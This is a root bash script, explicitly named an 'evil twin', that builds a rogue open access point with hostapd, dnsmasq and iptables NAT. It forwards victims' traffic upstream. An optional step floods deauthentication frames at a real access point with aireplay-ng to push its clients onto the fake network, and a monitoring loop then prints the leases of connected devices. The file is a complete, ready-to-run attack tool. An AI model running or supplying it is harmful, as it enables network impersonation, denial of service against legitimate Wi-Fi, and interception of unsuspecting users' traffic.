#!/bin/bash
# Evil-Twin  –  REVERSED ROLES  (hostapd on wlan0, Internet on wlan1)
# Save as:  evil-reverse.sh   &&   chmod +x evil-reverse.sh

set -e
if [[ $EUID -ne 0 ]]; then
    echo "This script must be run as root"
    exit 1
fi

####################  CONFIG  ####################
AP_IFACE="wlan0"                 # Intel card  →  AP
INET_IFACE="wlan1"               # USB dongle  →  Internet client
ROUTER_IP="192.168.66.1"
DHCP_RANGE="192.168.66.10,192.168.66.250"
CHANNEL="6"
SSID="dadi"
##################################################

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; NC='\033[0m'

cleanup(){
  echo -e "\n${YELLOW}[*] Cleaning up...${NC}"
  pkill -f hostapd dnsmasq aireplay-ng 2>/dev/null || true
  iptables -t nat -F 2>/dev/null || true
  iptables -F 2>/dev/null || true
  ip addr flush dev "$AP_IFACE" 2>/dev/null || true
  ip link set mon0 down 2>/dev/null && iw dev mon0 del 2>/dev/null || true
  systemctl restart NetworkManager 2>/dev/null || true
  echo -e "${GREEN}[+] Cleanup complete${NC}"
  exit 0
}
trap cleanup INT TERM EXIT

########## 1.  CONNECT USB-DONGLE TO INTERNET ##########
echo -e "${YELLOW}[*] Connecting $INET_IFACE to upstream Wi-Fi...${NC}"
nmcli device disconnect "$AP_IFACE" 2>/dev/null || true   # free AP card
nmcli radio wifi on
nmcli dev wifi rescan
read -p "Upstream Wi-Fi SSID: " UP_SSID
read -p "Upstream Wi-Fi password (leave empty for open): " UP_PASS

if [[ -z "$UP_PASS" ]]; then
    nmcli dev wifi connect "$UP_SSID" ifname "$INET_IFACE" \
          802-11-wireless-security.key-mgmt none
else
    nmcli dev wifi connect "$UP_SSID" password "$UP_PASS" ifname "$INET_IFACE" \
          802-11-wireless-security.key-mgmt wpa-psk
fi

until ping -c 1 -I "$INET_IFACE" 8.8.8.8 &>/dev/null; do
  echo -e "${RED}[!] No Internet yet on $INET_IFACE – retrying...${NC}"
  sleep 5
done
echo -e "${GREEN}[+] Internet OK via $INET_IFACE${NC}"

########## 2.  HOSTAPD CONFIG ##########
cat >/tmp/hostapd.conf <<EOF
interface=$AP_IFACE
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CHANNEL
wpa=0
ignore_broadcast_ssid=0
EOF

########## 3.  DHCP CONFIG ##########
cat >/tmp/dnsmasq.conf <<EOF
interface=$AP_IFACE
dhcp-range=$DHCP_RANGE,12h
dhcp-option=3,$ROUTER_IP
dhcp-option=6,$ROUTER_IP
bind-interfaces
EOF

########## 4.  IPTABLES / NAT ##########
echo 1 >/proc/sys/net/ipv4/ip_forward
iptables -t nat -F; iptables -F
iptables -t nat -A POSTROUTING -o "$INET_IFACE" -j MASQUERADE
iptables -A FORWARD -i "$AP_IFACE" -o "$INET_IFACE" -j ACCEPT
iptables -A FORWARD -i "$INET_IFACE" -o "$AP_IFACE" -m state --state RELATED,ESTABLISHED -j ACCEPT

########## 5.  START AP ##########
echo -e "${YELLOW}[*] Bringing up AP '$SSID' on $AP_IFACE ...${NC}"
ip addr flush dev "$AP_IFACE"
ip link set "$AP_IFACE" up
ip addr add "$ROUTER_IP/24" dev "$AP_IFACE"
hostapd /tmp/hostapd.conf -B
sleep 2
dnsmasq -C /tmp/dnsmasq.conf -B

########## 6.  OPTIONAL DE-AUTH ##########
read -p "De-auth real AP? (y/n): " DE
if [[ $DE =~ ^[Yy]$ ]]; then
  read -p "Real AP BSSID: " RBSSID
  iw dev "$INET_IFACE" interface add mon0 type monitor
  ip link set mon0 up
  aireplay-ng -0 0 -a "$RBSSID" mon0 &
fi

########## 7.  MONITOR ##########
echo -e "${GREEN}[+] REVERSE EVIL-TWIN RUNNING – '$SSID' on $AP_IFACE ${NC}"
while true; do
  ping -c 1 -I "$INET_IFACE" 8.8.8.8 &>/dev/null || echo -e "${RED}[!] Internet lost${NC}"
  [[ -f /var/lib/misc/dnsmasq.leases ]] && grep . /var/lib/misc/dnsmasq.leases
  sleep 10
done
